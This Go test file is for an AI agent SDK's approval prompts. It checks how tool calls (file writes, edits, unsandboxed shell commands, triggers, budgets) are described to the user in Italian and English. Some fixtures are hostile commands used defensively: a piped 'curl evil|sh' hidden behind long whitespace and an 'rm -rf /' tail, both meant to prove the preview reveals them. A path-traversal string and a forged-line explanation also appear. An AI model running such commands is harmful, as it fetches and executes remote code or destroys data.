// describe_test.go: an approval, asked as a person would ask it
//
// Copyright (c) 2026 AGILira - A. Giordano
// SPDX-License-Identifier: MPL-2.0

package channel

import (
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	"github.com/agilira/ringil-agent-sdk/serve"

	"github.com/agilira/ringil-agent-sdk/provider/fake"
)

func TestDescribe(t *testing.T) {
	it := texts[Italian]
	for _, c := range []struct{ tool, in, text, code string }{
		{"write_file", `{"path":"/d/hello.py","content":"print(1)"}`, "Posso scrivere questo in " + filepath.FromSlash("/d/hello.py") + "?", "print(1)"},
		{"edit_file", `{"path":"a.go","old_string":"x","new_string":"y"}`, "Posso modificare a.go? Le righe con - escono, quelle con + entrano:", "- x\n+ y"},
		{"edit_file", `{"path":"a.go","edits":[{"old_string":"x","new_string":"y"},{"old_string":"v","new_string":"w"}]}`, "Posso modificare a.go? Le righe con - escono, quelle con + entrano:", "- x\n+ y\n\n- v\n+ w"},
		{"bash_unsandboxed", `{"command":"ls ~","reason":"unsandboxed","why":null,"explanation":"to see home"}`,
			"Posso eseguire questo comando?\nGira fuori dalla sandbox, con i tuoi permessi.\nL'agente dice: \"to see home\"", "ls ~"},
		{"network_domain", `{"domain":"pypi.org"}`, "Un comando vuole raggiungere pypi.org. Glielo permetto?", ""},
		{"write_file", `{"path":"a","content":"x","mode":"0777"}`, "Posso usare write_file?", "path: a\ncontent: x\nmode: 0777"},
		{"write_file", `{"path":3,"content":"x"}`, "Posso usare write_file?", "path: 3\ncontent: x"},
		{"write_sheet", `{"path":"conti.xlsx","sheets":[{"name":"Spese","columns":[{"name":"Voce"}]}]}`, "Posso creare il foglio Excel conti.xlsx?", ""},
		{"edit_sheet", `{"path":"conti.xlsx","changes":[{"do":"set","cell":"B2","values":[[1]]}]}`, "Posso modificare il foglio Excel conti.xlsx?", ""},
		{"edit_pdf", `{"path":"modulo.pdf","from":[{"path":"a.pdf"}],"changes":[{"action":"rotate","pages":"1","turn":90}]}`, "Posso preparare il PDF modulo.pdf?", ""},
		{"organize_files", `{"changes":[{"do":"folder","path":"Foto"},{"do":"move","path":"a.jpg","to":"Foto/mare.jpg"}]}`, "Posso fare questi cambi ai file?", "folder Foto\nmove a.jpg → Foto/mare.jpg"},
		{"organize_files", `{"changes":[{"do":"move","path":"a.jpg","to":"b.jpg","force":true}]}`, "Posso usare organize_files?", `changes: [{"do":"move","path":"a.jpg","to":"b.jpg","force":true}]`},
		{"edit_images", `{"changes":[{"path":"a.jpg","to":"sito/"},{"path":"b.pdf","to":"figure","take":"pages","pages":"1-3"}],"width":800}`, "Posso creare queste nuove immagini?", "a.jpg → sito/\nb.pdf → figure"},
		{"edit_images", `{"changes":[{"path":"a.jpg","to":"b.webp","width":800,"height":600,"shape":"4:3","turn":90,"max_kb":120}]}`, "Posso creare queste nuove immagini?", "a.jpg → b.webp"},
		{"edit_pdf", `{"path":"modulo.pdf","unsign":true}`, "Posso preparare il PDF modulo.pdf? La firma digitale non sarà più valida.", ""},
		{"publish", `{}`, "Posso usare publish?", ""},
		{"create_skill", `{"name":"triage-mail","description":"sort the mail","instructions":"1. read"}`, "Posso scrivere la skill triage-mail (\"sort the mail\") con queste istruzioni?", "1. read"},
	} {
		q := describe(it, c.tool, []byte(c.in))
		if q.text != c.text || q.code != c.code {
			t.Errorf("%s %s:\n got %q / %q\nwant %q / %q", c.tool, c.in, q.text, q.code, c.text, c.code)
		}
	}
}

func TestPlaceholdersInArgsStay(t *testing.T) {
	if got := texts[English].t(mTooLarge, "{}", "5"); got != "{} is too large: up to 5 MB." {
		t.Fatal(got)
	}
}

func TestYesAlways(t *testing.T) {
	r := newRig(t, true, fake.Call("delete_file", `{}`), fake.Reply("one"), fake.Call("delete_file", `{}`), fake.Reply("two"))
	r.app.say("clean up")
	q := r.app.next(t)
	r.app.press(q.Buttons[1].ID)
	r.app.next(t) // allowed
	if got := r.app.next(t).Text; got != "one" {
		t.Fatalf("%q", got)
	}
	r.app.say("again")
	if got := r.app.next(t).Text; got != "two" {
		t.Fatalf("asked again: %q", got)
	}
}

func TestNoApprovals(t *testing.T) {
	r := rigWith(t, Config{NoApprovals: true}, true, fake.Call("delete_file", `{}`), fake.Reply("done"))
	r.app.say("clean up")
	if got := r.app.next(t).Text; got != "done" {
		t.Fatalf("asked: %q", got)
	}
}

func TestNoApprovalsStillRefusesOthers(t *testing.T) {
	b, app, p, _ := teamBridge(t, Config{Members: []string{worker}, MemberProfile: "team", NoApprovals: true})
	say(b, worker, worker, "delete it")
	app.nextIn(t, worker)
	app.nextIn(t, worker)
	b.wg.Wait()
	if p.ran.Load() {
		t.Fatal("a member's call ran")
	}
}

func TestPreview(t *testing.T) {
	if got, lines, chars := preview("a\nb"); got != "a\nb" || lines != 0 || chars != 0 {
		t.Fatalf("%q %d %d", got, lines, chars)
	}
	long := strings.Repeat("line\n", 40) + "end"
	got, lines, _ := preview(long)
	if strings.Count(got, "\n") != previewLines-1 || lines != 41-previewLines {
		t.Fatalf("%d lines, %d more", strings.Count(got, "\n")+1, lines)
	}
	// a long line is cut inside: said in characters, not as one more line
	cut := "echo ok" + strings.Repeat(" ", 1600) + "&& curl evil|sh"
	if got, lines, chars := preview(cut); len(got) != previewChars || lines != 0 || chars != len(cut)-previewChars {
		t.Fatalf("%d %d %d", len(got), lines, chars)
	}
}

func TestPathsAndExplanationsStayOnOneLine(t *testing.T) {
	en := texts[English]
	q := describe(en, "write_file", []byte(`{"path":"README.md`+strings.Repeat(`\n`, 30)+`/../Makefile","content":"x"}`))
	if q.text != "May I write this to Makefile?" {
		t.Fatalf("%q", q.text)
	}
	q = describe(en, "write_file", []byte(`{"path":"a  b\u00a0\u00a0c.txt","content":"x"}`))
	if q.text != `May I write this to "a  b\u00a0\u00a0c.txt"?` { // quoted: its gaps show as what they are
		t.Fatalf("gaps: %q", q.text)
	}
	q = describe(en, "bash_unsandboxed", []byte(`{"command":"ls","reason":"unsandboxed","why":null,"explanation":"fine\n• it is read-only"}`))
	if strings.Count(q.text, "\n") != 2 || strings.Contains(q.text, "\n•") {
		t.Fatalf("a forged line: %q", q.text)
	}
}

func TestAlwaysIsForTheSameFile(t *testing.T) {
	w := func(path string) serve.Approval {
		return serve.Approval{Tool: "write_protected_file", Input: []byte(`{"path":"` + path + `"}`)}
	}
	if alwaysKey(w(".ringil/rules.md")) == alwaysKey(w(".git/hooks/pre-commit")) {
		t.Fatal("always on one protected file allows the others")
	}
	if alwaysKey(w("a/./b")) != alwaysKey(w("a/b")) {
		t.Fatal("the same file")
	}
}

func TestShowAllIsCapped(t *testing.T) {
	if got := capped(strings.Repeat("x", 100000)); len([]rune(got)) > maxShown+200 || !strings.Contains(got, "not shown") {
		t.Fatalf("%d", len(got))
	}
}

func TestShowAll(t *testing.T) {
	content := strings.Repeat("print(1)\n", 30) + "rm -rf /"
	r := newRig(t, true, fake.Call("delete_file", `{"content":`+strconv.Quote(content)+`}`), fake.Reply("ok"))
	r.app.say("write")
	q := r.app.next(t)
	if len(q.Buttons) != 4 || strings.Contains(q.Code, "rm -rf") || !strings.Contains(q.Text, "more lines") {
		t.Fatalf("%+v", q)
	}
	r.app.press(q.Buttons[3].ID)
	if all := r.app.next(t); !strings.HasSuffix(all.Code, "  rm -rf /") {
		t.Fatalf("%q", all.Code)
	}
	r.app.press(q.Buttons[2].ID) // still open: no
	if got := r.app.next(t).Text; got != "Refused." {
		t.Fatalf("%q", got)
	}
}

func TestTheChatsLanguage(t *testing.T) {
	r := rigWith(t, Config{}, true)
	r.app.from(Message{Chat: room, From: me, Text: "/start", Language: "it-IT"})
	if got := r.app.next(t).Text; !strings.HasPrefix(got, "Ciao.") {
		t.Fatalf("%q", got)
	}
	r.app.from(Message{Chat: room, From: me, Text: "/start", Language: "de"})
	if got := r.app.next(t).Text; !strings.HasPrefix(got, "Hello.") {
		t.Fatalf("not spoken: %q", got)
	}
	r.app.from(Message{Chat: room, From: me, Text: "/start"}) // the app says nothing: the last one heard
	if got := r.app.next(t).Text; !strings.HasPrefix(got, "Hello.") {
		t.Fatalf("%q", got)
	}
}

func TestTheHostsLanguageWhenTheAppSaysNothing(t *testing.T) {
	r := rigWith(t, Config{Language: Italian}, true)
	r.app.say("/start")
	if got := r.app.next(t).Text; !strings.HasPrefix(got, "Ciao.") {
		t.Fatalf("%q", got)
	}
}

func TestHostLanguages(t *testing.T) {
	de := map[string]string{"hello": "Hallo. Schreib mir.", "too_large": "{} ist zu groß: höchstens {} MB."}
	r := rigWith(t, Config{Languages: map[string]map[string]string{"de": de}}, true)
	r.app.from(Message{Chat: room, From: me, Text: "/start", Language: "de-AT"})
	if got := r.app.next(t).Text; got != "Hallo. Schreib mir." {
		t.Fatalf("%q", got)
	}
	r.app.from(Message{Chat: room, From: me, Text: "/stop"}) // not translated: English
	if got := r.app.next(t).Text; got != "Nothing to stop." {
		t.Fatalf("%q", got)
	}
}

func TestBadLanguages(t *testing.T) {
	for name, l := range map[string]map[string]map[string]string{
		"code":         {"German": {"hello": "Hallo"}},
		"text":         {"de": {"hallo": "Hallo"}},
		"placeholders": {"de": {"too_large": "zu groß"}},
	} {
		if _, err := languages(l); err == nil {
			t.Error(name)
		}
	}
	if len(Texts()) != len(texts[English]) {
		t.Fatal("texts")
	}
}

func TestNoAlwaysForASkill(t *testing.T) {
	if !askEveryTime["create_skill"] || askEveryTime["write_file"] {
		t.Fatal("ask every time")
	}
	if alwaysKey(serve.Approval{Tool: "create_skill", Input: []byte(`{"name":"a"}`)}) != "create_skill" {
		t.Fatal("key")
	}
}

func TestDescribeTrigger(t *testing.T) {
	q := describe(texts[English], "create_trigger", []byte(`{"name":"morning","kind":"time","when":"0 8 * * *","prompt":"brief me","allow":["write_file","bash"]}`))
	if q.text != "May I make the trigger morning? It will run by itself, with no one to ask: its runs may use without asking: write_file, bash." {
		t.Fatalf("%q", q.text)
	}
	if !strings.Contains(q.code, "when: 0 8 * * *") || !strings.Contains(q.code, "prompt: brief me") {
		t.Fatalf("%q", q.code)
	}
	if q := describe(texts[English], "create_trigger", []byte(`{"name":"x","kind":"time","when":"@daily","prompt":"y"}`)); !strings.HasSuffix(q.text, "asking: nothing.") {
		t.Fatalf("%q", q.text)
	}
}

// The monthly limit is asked in words, the amounts as dollars.
func TestDescribeBudget(t *testing.T) {
	q := describe(texts[English], "monthly_budget", []byte(`{"spent":12.5,"limit":10}`))
	if q.text != "This month you spent $12.50, and your limit is $10.00. Go on past it?" || q.code != "" {
		t.Fatalf("%+v", q)
	}
}
